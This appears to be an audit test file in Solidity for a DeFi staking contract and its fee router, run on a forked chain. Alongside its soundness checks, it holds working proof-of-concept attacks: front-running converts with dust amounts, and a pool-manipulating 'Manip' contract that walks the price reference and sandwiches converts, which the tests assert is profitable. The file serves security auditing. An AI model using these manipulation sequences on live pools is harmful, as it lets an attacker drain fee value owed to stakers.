// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {PactolusStaking} from "../../src/PactolusStaking.sol";
import {PactolusFeeRouter} from "../../src/PactolusFeeRouter.sol";
import {FullMath} from "../../src/lib/FullMath.sol";
import {
    PoolKey, IPoolManager, IStateView, ModifyLiquidityParams, SwapParams, IUnlockCallback
} from "../../src/interfaces/IUniswapV4.sol";

interface IT {
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

/// PCTLS is a reward-bearing token (Kinetiq launcher clone): holders earn native HYPE from the buy tax.
interface IPctls is IT {
    function earned(address) external view returns (uint256);
    function claimRewards(address) external;
    function pushRewards(address[] calldata) external;
    function distribute() external returns (uint256);
    function isExcluded(address) external view returns (bool);
    function rewardAsset() external view returns (address);
}

/// pool manipulator / LP (atomic swaps to a price, liquidity add/remove)
contract Manip is IUnlockCallback {
    IPoolManager immutable pm;
    PoolKey key;
    constructor(IPoolManager _pm, PoolKey memory k) { pm = _pm; key = k; }
    receive() external payable {}
    function swapTo(uint160 cur, uint160 lim) external {
        if (cur == lim) return;
        pm.unlock(abi.encode(uint8(1), abi.encode(lim < cur, lim)));
    }
    function liq(int24 l, int24 u, int256 d) external { pm.unlock(abi.encode(uint8(0), abi.encode(l, u, d))); }
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (uint8 a, bytes memory args) = abi.decode(data, (uint8, bytes));
        int256 delta;
        if (a == 0) {
            (int24 l, int24 u, int256 d) = abi.decode(args, (int24, int24, int256));
            (delta,) = pm.modifyLiquidity(key, ModifyLiquidityParams(l, u, d, bytes32(0)), "");
        } else {
            (bool z, uint160 lim) = abi.decode(args, (bool, uint160));
            delta = pm.swap(key, SwapParams(z, -int256(1e40), lim), "");
        }
        _s(key.currency0, int128(delta >> 128));
        _s(key.currency1, int128(delta));
        return "";
    }
    function _s(address c, int128 amt) internal {
        if (amt < 0) {
            uint256 owe = uint256(uint128(-amt));
            if (c == address(0)) pm.settle{value: owe}();
            else { pm.sync(c); IT(c).transfer(address(pm), owe); pm.settle(); }
        } else if (amt > 0) pm.take(c, address(this), uint256(uint128(amt)));
    }
}

contract AuditStakingTest is Test {
    IPoolManager constant PM = IPoolManager(0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1);
    IStateView constant SV = IStateView(0x27eD73aE0652fdCf71d6793412A7525f32bE9dfE);
    address constant PCTLS = 0xdcF07e937fc04aC32CA58d5C580753497451e4c0;
    address constant USDC = 0xb47c4C8F73F009CC0C0d3f92B388d13E293F0B65;
    address constant KNTQ = 0xe45a355d9e9cAd2aD85F2d03E3eE3102A036acF0;
    address constant ICE = 0x49c08C6Bb912f512A467a2973FB93Cb2c91436dE;
    address constant MONTRA = 0x063F7Cc5339f92a5FD7BaF3D22233044FdA1F327;
    address constant HERMES = 0x1de6DC5e51967671Bbc85244A5cE29aeF141B7D9;

    PactolusStaking staking;
    PactolusFeeRouter router;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address eve = makeAddr("eve");

    function setUp() public virtual {
        vm.createSelectFork(vm.rpcUrl("elysium"));
        staking = new PactolusStaking(PCTLS, USDC);
        // exactly the DeployV7 routes and tip
        PactolusFeeRouter.RouteInit[] memory r = new PactolusFeeRouter.RouteInit[](4);
        r[0] = PactolusFeeRouter.RouteInit(KNTQ, PoolKey(address(0), KNTQ, 3000, 60, address(0)), 1_500e18);
        r[1] = PactolusFeeRouter.RouteInit(ICE, PoolKey(ICE, USDC, 10_000, 100, address(0)), 1_100_000e18);
        r[2] = PactolusFeeRouter.RouteInit(MONTRA, PoolKey(MONTRA, USDC, 20_000, 200, address(0)), 20_000e18);
        r[3] = PactolusFeeRouter.RouteInit(HERMES, PoolKey(HERMES, USDC, 40_000, 400, address(0)), 750_000e18);
        router = new PactolusFeeRouter(PM, SV, address(staking), 0, r);
    }

    receive() external payable {}

    // ------------------------------------------------------------------ helpers
    function _fwd(uint256 s) internal { vm.warp(vm.getBlockTimestamp() + s); }

    function _price(PoolKey memory k) internal view returns (uint160 p) { (p,,,) = SV.getSlot0(keccak256(abi.encode(k))); }

    function _ref(address t) internal view returns (uint160 ref, uint8 agree) { (,,,, ref,,, agree,) = router.routes(t); }

    /// sqrt price scaled by sqrt(1 + bps/1e4) (bps may be negative), i.e. price moved by bps
    function _mul(uint160 p, int256 bps) internal pure returns (uint160) {
        uint256 f = uint256(int256(1e18) + bps * 1e14);
        return uint160(uint256(p) * _sqrt(f * 1e18) / 1e18);
    }

    function _sqrt(uint256 y) internal pure returns (uint256 z) {
        z = y; uint256 x = y / 2 + 1;
        while (x < z) { z = x; x = (y / x + x) / 2; }
    }

    /// value of `a0` token0 in token1 at sqrt price p
    function _v(uint256 a0, uint160 p) internal pure returns (uint256) {
        return FullMath.mulDiv(FullMath.mulDiv(a0, p, 2 ** 96), p, 2 ** 96);
    }

    function _givePctls(address to, uint256 a) internal {
        vm.prank(address(PM)); // PM holds most of the PCTLS (it is excluded from PCTLS holder rewards)
        IT(PCTLS).transfer(to, a);
        vm.prank(to);
        IT(PCTLS).approve(address(staking), type(uint256).max);
    }

    // ================================================================== FINDING 1
    /// PCTLS pays its (non-excluded) holders native HYPE. PactolusStaking is a non-excluded holder of every staked
    /// PCTLS, so it accrues that HYPE, but it has no receive() and no function to claim it: the push to it fails
    /// silently and the HYPE is stuck in PCTLS forever. Stakers lose the holder yield of everything they stake.
    function poc_F1_pctlsHolderRewardsOfStakedTokensAreLost() public {
        assertEq(IPctls(PCTLS).rewardAsset(), address(0), "PCTLS rewards are native HYPE");
        assertFalse(IPctls(PCTLS).isExcluded(address(staking)), "staking earns PCTLS holder rewards");

        _givePctls(alice, 10_000_000e18);
        _givePctls(bob, 10_000_000e18);
        vm.prank(alice);
        staking.stake(10_000_000e18); // alice stakes, bob just holds

        // HYPE holder rewards arrive at PCTLS (this is what the buy tax does) and stream over 1h
        vm.deal(address(this), 100 ether);
        (bool ok,) = PCTLS.call{value: 100 ether}("");
        assertTrue(ok);
        IPctls(PCTLS).distribute();
        _fwd(2 hours);

        uint256 eStaking = IPctls(PCTLS).earned(address(staking));
        uint256 eBob = IPctls(PCTLS).earned(bob);
        console2.log("PCTLS HYPE earned by staking contract", eStaking);
        console2.log("PCTLS HYPE earned by bob (same size)  ", eBob);
        assertGt(eStaking, 0);
        assertApproxEqRel(eStaking, eBob, 1e15);

        // anyone can push bob's to bob (minus a small bounty); the same push to the staking contract delivers nothing
        address[] memory a = new address[](1);
        a[0] = bob;
        IPctls(PCTLS).pushRewards(a);
        console2.log("bob received HYPE", bob.balance);
        assertApproxEqRel(bob.balance, eBob, 0.01e18);

        a[0] = address(staking);
        IPctls(PCTLS).pushRewards(a);                           // does not revert ...
        IPctls(PCTLS).claimRewards(address(staking));
        assertEq(address(staking).balance, 0, "... but nothing arrives");
        assertEq(IPctls(PCTLS).earned(address(staking)), eStaking, "stuck in PCTLS forever");
        // and the contract has no function that could call PCTLS.claimRewards for itself
    }

    // ================================================================== FINDING 2
    /// convert() lets anyone pick a dust amountIn and still consumes the route's 30-minute swap slot. Calling it
    /// with dust right when the slot opens (front-running honest converts) blocks conversion indefinitely at the
    /// cost of gas; with tip = 0 there is no incentive for anyone else to race.
    function poc_F2_dustConvertLocksRouteSwapSlot() public {
        deal(KNTQ, address(router), 100_000e18);
        _fwd(30 minutes); router.poke(KNTQ);
        _fwd(30 minutes); router.poke(KNTQ);

        uint256 converted;
        for (uint256 i; i < 48; i++) { // one day
            // attacker: 1e6 wei of KNTQ (worth ~2.6e3 wei HYPE)
            vm.prank(eve);
            (uint256 used,) = router.convert(KNTQ, 1e6, 0);
            converted += used;
            // honest converter in the same block / any time in the next 30 min
            vm.expectRevert(PactolusFeeRouter.TooSoon.selector);
            router.convert(KNTQ, type(uint256).max, 0);
            _fwd(30 minutes);
            router.poke(KNTQ); // the reference stays fresh, the route is otherwise ready
        }
        console2.log("KNTQ converted in 24h (wei)", converted);
        assertEq(converted, 48e6);
        assertEq(IT(KNTQ).balanceOf(address(router)), 100_000e18 - 48e6, "fees never get sold");
    }

    // ================================================================== reference walk (residual risk)
    struct W { uint160 m; uint256 a0; uint256 a1; uint256 r0; uint256 r1; }

    /// Walk the ICE/USDC 1% reference down by `steps` x 0.5% (atomic: push pool, poke, restore), then run
    /// `cycles` sandwiched converts at the walked reference. `lpX` = extra liquidity the attacker adds itself
    /// (multiples of the pool's current in-range liquidity; 0 = attacker is not an LP).
    function _walk(address token, PoolKey memory k, uint256 steps, uint256 cycles, uint256 lpX, int24 lo, int24 hi)
        internal returns (int256 attackerPnl, int256 routerLoss)
    {
        Manip m = new Manip(PM, k);
        deal(token, address(m), 1e33);
        deal(USDC, address(m), 1e15);
        deal(token, address(router), 1e30);
        W memory w;
        w.m = _price(k);
        uint128 L = SV.getLiquidity(keccak256(abi.encode(k)));
        (w.a0, w.a1) = (IT(token).balanceOf(address(m)), IT(USDC).balanceOf(address(m)));
        if (lpX > 0) m.liq(lo, hi, int256(uint256(L) * lpX));

        for (uint256 i; i < steps; i++) {
            _fwd(30 minutes);
            (uint160 ref,) = _ref(token);
            m.swapTo(_price(k), _mul(ref, -70)); // pool 0.7% under the reference: within the 1% band
            router.poke(token);                   // reference steps down 0.5%
            m.swapTo(_price(k), w.m);             // back to market
        }
        (uint160 walked, uint8 agree) = _ref(token);
        console2.log("ref/market price x1e4, agree", FullMath.mulDiv(walked, walked, w.m) * 1e4 / w.m, agree);

        for (uint256 c; c < cycles; c++) {
            _fwd(30 minutes);
            (uint160 ref,) = _ref(token);
            m.swapTo(_price(k), _mul(ref, -70));
            router.poke(token);
            (ref,) = _ref(token);
            m.swapTo(_price(k), ref);           // pool at the walked reference (band ok)
            uint256 b0 = IT(token).balanceOf(address(router));
            uint256 u0 = IT(USDC).balanceOf(address(router));
            router.convert(token, type(uint256).max, 0);
            w.r0 += b0 - IT(token).balanceOf(address(router));
            w.r1 += IT(USDC).balanceOf(address(router)) - u0;
            m.swapTo(_price(k), w.m);           // back-run to market
        }
        if (lpX > 0) m.liq(lo, hi, -int256(uint256(L) * lpX));
        // everything valued in USDC at the market price
        attackerPnl = int256(IT(USDC).balanceOf(address(m))) - int256(w.a1)
            + (int256(_v(IT(token).balanceOf(address(m)), w.m)) - int256(_v(w.a0, w.m)));
        routerLoss = int256(_v(w.r0, w.m)) - int256(w.r1);
        console2.log("router sold (USDC value at market)", _v(w.r0, w.m));
        console2.log("router got USDC                  ", w.r1);
    }

    /// Not an LP: the round-trip LP fees of the manipulation cost more than the discount gained (on all four
    /// deploy routes the fill per convert is capped by IMPACT_BPS, and fee >= 0.3%).
    function test_W1_referenceWalkICE_noLP_unprofitable() public {
        (int256 pnl, int256 loss) = _walk(ICE, PoolKey(ICE, USDC, 10_000, 100, address(0)), 30, 48, 0, 0, 0);
        console2.log("attacker PnL (USDC wei)"); console2.logInt(pnl);
        console2.log("router loss  (USDC wei)"); console2.logInt(loss);
        assertLt(pnl, 0);
    }

    /// The attacker first adds its own concentrated liquidity (10x the pool's) around the walk range: most of
    /// the manipulation fees are paid to itself, the router's sale fills up to maxSwap, and the walk pays.
    function poc_W2_referenceWalkICE_attackerLiquidity() public {
        PoolKey memory k = PoolKey(ICE, USDC, 10_000, 100, address(0));
        (, int24 tick,,) = SV.getSlot0(keccak256(abi.encode(k)));
        int24 hi = (tick / 100) * 100 + 100;
        int24 lo = hi - 3_000; // ~ -26%
        (int256 pnl, int256 loss) = _walk(ICE, k, 30, 48, 10, lo, hi);
        console2.log("attacker PnL (USDC wei)"); console2.logInt(pnl);
        console2.log("router loss  (USDC wei)"); console2.logInt(loss);
        assertGt(pnl, 0, "walk is profitable");
        assertGt(loss, 1_000e6, "stakers lose > $1k of fee value in 24h");
    }

    function poc_W3_referenceWalkMONTRA_attackerLiquidity() public {
        PoolKey memory k = PoolKey(MONTRA, USDC, 20_000, 200, address(0));
        (, int24 tick,,) = SV.getSlot0(keccak256(abi.encode(k)));
        int24 hi = (tick / 200) * 200 + 200;
        int24 lo = hi - 3_000;
        (int256 pnl, int256 loss) = _walk(MONTRA, k, 30, 48, 10, lo, hi);
        console2.log("attacker PnL (USDC wei)"); console2.logInt(pnl);
        console2.log("router loss  (USDC wei)"); console2.logInt(loss);
        assertGt(pnl, 0, "walk is profitable");
        assertGt(loss, 1_000e6, "stakers lose > $1k of fee value in 24h");
    }

    function test_W4_referenceWalkHERMES_attackerLiquidity() public {
        PoolKey memory k = PoolKey(HERMES, USDC, 40_000, 400, address(0));
        (, int24 tick,,) = SV.getSlot0(keccak256(abi.encode(k)));
        int24 hi = (tick / 400) * 400 + 400;
        int24 lo = hi - 3_200;
        (int256 pnl, int256 loss) = _walk(HERMES, k, 30, 48, 10, lo, hi);
        console2.log("attacker PnL (USDC wei)"); console2.logInt(pnl);
        console2.log("router loss  (USDC wei)"); console2.logInt(loss);
        assertLt(pnl, 0, "4% pool: manipulation fees exceed the discount");
    }

    // ================================================================== staking: checked and sound
    /// dust notifies (while a stream runs, or after it ended) never lower the rate seen by stakers
    function test_S1_dustNotifyCannotSlowStream() public {
        _givePctls(alice, 1_000e18);
        vm.prank(alice); staking.stake(1_000e18);
        deal(USDC, address(this), 1e12);
        IT(USDC).approve(address(staking), type(uint256).max);
        staking.notifyReward(USDC, 7_000e6);
        (,, uint256 rate0,,) = staking.rewards(USDC);
        for (uint256 i; i < 50; i++) { _fwd(1 hours); staking.notifyReward(USDC, 1); }
        (,, uint256 rate1,,) = staking.rewards(USDC);
        assertGe(rate1, rate0);
        _fwd(8 days);
        vm.prank(alice); staking.claim();
        assertApproxEqAbs(IT(USDC).balanceOf(alice), 7_000e6, 2);     // full first stream, at its full rate
        _fwd(8 days);                                                  // the 50 queued wei stream afterwards
        vm.prank(alice); staking.claim();
        assertApproxEqAbs(IT(USDC).balanceOf(alice), 7_000e6 + 50, 3);
    }

    /// huge stake (~all PCTLS supply), 6-dec USDC dust and huge HYPE: no overflow, no lost precision beyond wei,
    /// solvency holds; then a 1-wei staker alone receives a big stream without overflow.
    function test_S2_extremesAndSolvency() public {
        _givePctls(alice, 400_000_000e18);
        _givePctls(bob, 1);
        vm.prank(alice); staking.stake(400_000_000e18);
        deal(USDC, address(this), 1e18);
        IT(USDC).approve(address(staking), type(uint256).max);
        vm.deal(address(this), 1e30);
        staking.notifyReward(USDC, 1);                          // 1e-6 USDC
        staking.notifyReward{value: 1e27}(address(0), 1e27);                // 1e9 HYPE
        _fwd(3 days);
        vm.prank(alice); staking.unstake(400_000_000e18);       // nobody staked: stream pauses
        _fwd(30 days);
        vm.prank(bob); staking.stake(1);                        // 1 wei gets the rest
        staking.notifyReward(USDC, 1e15);
        _fwd(8 days);
        uint256 ea = staking.earned(alice, address(0)) ;
        uint256 eb = staking.earned(bob, address(0));
        assertLe(ea + eb, address(staking).balance, "solvent HYPE");
        assertApproxEqRel(ea + eb, 1e27, 1e12, "nothing lost");
        assertLe(staking.earned(alice, USDC) + staking.earned(bob, USDC), IT(USDC).balanceOf(address(staking)));
        vm.prank(alice); staking.claim();
        vm.prank(bob); staking.claim();
        assertLe(address(staking).balance, 1e12);
    }

    /// staking right before a large distribute and leaving one block later earns ~ dt / 7d of it
    function test_S3_snipeDistribute() public {
        _givePctls(alice, 1_000_000e18);
        _givePctls(eve, 100_000_000e18);
        vm.prank(alice); staking.stake(1_000_000e18);
        vm.deal(address(router), 1_000 ether);
        vm.prank(eve); staking.stake(100_000_000e18);
        router.distribute(address(0));
        _fwd(2);
        vm.startPrank(eve); staking.unstake(100_000_000e18); staking.claim(); vm.stopPrank();
        console2.log("sniper got (wei HYPE) of 1000 HYPE", eve.balance);
        assertLt(eve.balance, uint256(1_000 ether) * 3 / uint256(7 days));
    }
}
